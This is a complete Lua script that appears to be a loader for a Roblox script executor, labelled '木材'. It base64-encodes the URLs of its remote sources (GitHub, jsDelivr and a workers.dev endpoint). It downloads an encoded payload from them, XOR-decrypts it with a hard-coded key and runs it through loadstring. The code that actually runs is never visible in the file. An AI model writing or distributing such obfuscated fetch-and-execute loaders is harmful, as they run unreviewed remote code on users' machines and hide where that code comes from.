local NAME = "木材"
local B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local M = {}
for i = 1, #B64 do
    M[string.sub(B64, i, i)] = i - 1
end

local function D(str)
    local out = {}
    local buf, bits = 0, 0
    for i = 1, #str do
        local ch = string.sub(str, i, i)
        if ch == "=" then
            break
        end
        local v = M[ch]
        if v then
            buf = buf * 64 + v
            bits = bits + 6
            if bits >= 8 then
                bits = bits - 8
                local div = 2 ^ bits
                out[#out + 1] = string.char(math.floor(buf / div) % 256)
                buf = buf % div
            end
        end
    end
    return table.concat(out)
end

local KEY = D("V29vZE1hc3RlcktleV8yMDI2")
local JSDELIVR = D("aHR0cHM6Ly9jZG4uanNkZWxpdnIubmV0L2doL2N0aG9ucml6dG9wMS1hbHQvMUBtYWluL3BheWxvYWQuYjY0P3Y9Mg==")
local GITHUB = D("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL2N0aG9ucml6dG9wMS1hbHQvMS9yZWZzL2hlYWRzL21haW4vcGF5bG9hZC5iNjQ=")
local WORKER = D("aHR0cHM6Ly93b29kLnFwcXA2Nzgud29ya2Vycy5kZXYvP2s9Y2hhbmdlX3RoaXNfc2VjcmV0XzlmM2EyYw==")

local function manualXor(a, b)
    local res, bit = 0, 1
    while a > 0 or b > 0 do
        local aa, bb = a % 2, b % 2
        if aa ~= bb then
            res = res + bit
        end
        a = math.floor(a / 2)
        b = math.floor(b / 2)
        bit = bit * 2
    end
    return res
end

local bxor = (type(bit32) == "table" and bit32.bxor) or manualXor

local function httpGet(u)
    local ok, body = pcall(function()
        return game:HttpGet(u)
    end)
    if ok and type(body) == "string" then
        return body
    end
    if type(httpget) == "function" then
        local ok2, body2 = pcall(httpget, u)
        if ok2 and type(body2) == "string" then
            return body2
        end
    end
    return nil
end

local function looksValid(body)
    if type(body) ~= "string" or #body < 1000 then
        return false
    end
    if string.find(body, "403 Forbidden", 1, true) or string.find(body, "404: Not Found", 1, true) then
        return false
    end
    local head = string.sub(body, 1, 64)
    for i = 1, #head do
        local ch = string.sub(head, i, i)
        if not M[ch] and ch ~= "=" and ch ~= "\n" and ch ~= "\r" and ch ~= " " then
            return false
        end
    end
    return true
end

local function withTime(u)
    local sep = string.find(u, "?", 1, true) and "&" or "?"
    return u .. sep .. "t=" .. tostring(os.time())
end

local sources = {}
local override = type(getgenv) == "function" and getgenv().WoodCloudURL or nil
if type(override) == "string" and override ~= "" then
    sources[#sources + 1] = override
end
sources[#sources + 1] = GITHUB
sources[#sources + 1] = JSDELIVR
sources[#sources + 1] = WORKER

local enc
local used
for _, u in ipairs(sources) do
    local body = httpGet(withTime(u))
    if looksValid(body) then
        enc = body
        used = u
        break
    end
end

if not enc then
    error("[" .. NAME .. "] 加载失败，检查网络")
end

local raw = D(enc)
if #raw < 64 then
    error("[" .. NAME .. "] 数据无效")
end

local klen = #KEY
local parts = table.create and table.create(#raw) or {}
for i = 1, #raw do
    local c = string.byte(raw, i)
    local k = string.byte(KEY, (i - 1) % klen + 1)
    parts[i] = string.char(bxor(c, k))
end
local src = table.concat(parts)

local fn, err = loadstring(src)
if not fn then
    error("[" .. NAME .. "] 编译失败：" .. tostring(err))
end

if type(getgenv) == "function" then
    getgenv().WoodCloudLoadedAt = os.time()
    getgenv().WoodCloudSource = used
end
fn()
